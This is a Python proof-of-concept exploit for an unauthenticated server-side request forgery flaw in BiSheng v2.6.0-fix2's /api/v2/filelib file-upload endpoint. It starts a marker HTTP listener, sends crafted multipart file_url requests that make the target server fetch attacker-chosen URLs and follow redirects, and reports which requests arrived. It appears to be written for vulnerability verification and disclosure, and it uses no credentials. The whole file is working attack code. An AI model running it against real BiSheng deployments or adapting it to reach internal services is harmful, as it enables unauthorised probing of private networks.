#!/usr/bin/env python3
# -*- coding: utf-8 -*-
# PoC — BiSheng v2.6.0-fix2 unauthenticated /api/v2/filelib SSRF (CWE-918, CVSS 8.6)
# Dynamically verified 2026-11-21 against BiSheng v2.6.0-fix2.

import http.server
import json
import os
import secrets
import threading
import time
import urllib.error
import urllib.request

BASE = os.environ.get("BISHENG_BASE", "http://127.0.0.1:7860").rstrip("/")
MARKER_HOST = os.environ.get("BISHENG_MARKER_HOST", "host.docker.internal")
MARKER_PORT = int(os.environ.get("BISHENG_MARKER_PORT", "18095"))
CLOSED_PORT = int(os.environ.get("BISHENG_CLOSED_PORT", "18096"))
TAG = "BISHENG_MARKER_" + secrets.token_hex(6)
HITS = []
LOCK = threading.Lock()


class MarkerHandler(http.server.BaseHTTPRequestHandler):
    def do_GET(self):
        with LOCK:
            HITS.append((self.path, self.headers.get("User-Agent", "")))
        if self.path.startswith("/redirect/"):
            suffix = self.path.split("/redirect/", 1)[1]
            self.send_response(302)
            self.send_header("Location", "/target/" + suffix)
            self.end_headers()
            return
        body = ("BISHENG_MARKER_BODY_" + TAG).encode()
        self.send_response(200)
        self.send_header("Content-Type", "text/plain")
        self.send_header("Content-Length", str(len(body)))
        self.end_headers()
        self.wfile.write(body)

    def log_message(self, *args):
        pass


def multipart(fields):
    boundary = "----BISHENG" + secrets.token_hex(8)
    chunks = []
    for name, value in fields.items():
        chunks.append(("--" + boundary + "\r\n").encode())
        chunks.append(('Content-Disposition: form-data; name="%s"\r\n\r\n' % name).encode())
        chunks.append((value + "\r\n").encode())
    chunks.append(("--" + boundary + "--\r\n").encode())
    return boundary, b"".join(chunks)


def post_file_url(file_url):
    boundary, body = multipart({"file_url": file_url})
    req = urllib.request.Request(
        BASE + "/api/v2/filelib/file/999999",
        data=body,
        method="POST",
    )
    req.add_header("Content-Type", "multipart/form-data; boundary=" + boundary)
    try:
        with urllib.request.urlopen(req, timeout=60) as resp:
            return resp.status, resp.read()
    except urllib.error.HTTPError as exc:
        return exc.code, exc.read()
    except urllib.error.URLError as exc:
        return -1, repr(exc).encode()


def business_code(raw):
    try:
        return json.loads(raw.decode("utf-8", "replace")).get("status_code")
    except Exception:
        return None


def show(label, status, raw):
    print("[*] %s: HTTP %s business_status_code %s" % (label, status, business_code(raw)))
    print("    " + raw.decode("utf-8", "replace")[:200].replace("\n", " "))


def main():
    server = http.server.ThreadingHTTPServer(("0.0.0.0", MARKER_PORT), MarkerHandler)
    thread = threading.Thread(target=server.serve_forever, daemon=True)
    thread.start()
    print("[*] benign marker listener on 0.0.0.0:%d, tag %s" % (MARKER_PORT, TAG))
    if MARKER_HOST in ("127.0.0.1", "localhost"):
        print("[*] note: 127.0.0.1 only works if the target runs on this host")
    try:
        status, raw = post_file_url("http://%s:%d/ssrf/%s" % (MARKER_HOST, MARKER_PORT, TAG))
        show("A anonymous SSRF, nonexistent KB", status, raw)

        status, raw = post_file_url("http://%s:%d/redirect/%s" % (MARKER_HOST, MARKER_PORT, TAG))
        show("B anonymous SSRF following 302", status, raw)

        status, raw = post_file_url("not-a-url")
        show("C negative invalid URL", status, raw)

        status, raw = post_file_url("http://%s:%d/closed/%s" % (MARKER_HOST, CLOSED_PORT, TAG))
        show("D negative closed port", status, raw)

        time.sleep(1)
        with LOCK:
            hits = list(HITS)
        print("[*] marker hits (%d):" % len(hits))
        for path, user_agent in hits:
            print("    path=%s user-agent=%s" % (path, user_agent))
        print("[*] expected: /ssrf/%s hit, /redirect/%s and /target/%s hit," % (TAG, TAG, TAG))
        print("    and no marker traffic for cases C or D")
    finally:
        server.shutdown()
        server.server_close()
        print("[*] marker listener stopped; no accounts, cookies, or tokens were used")


if __name__ == "__main__":
    main()
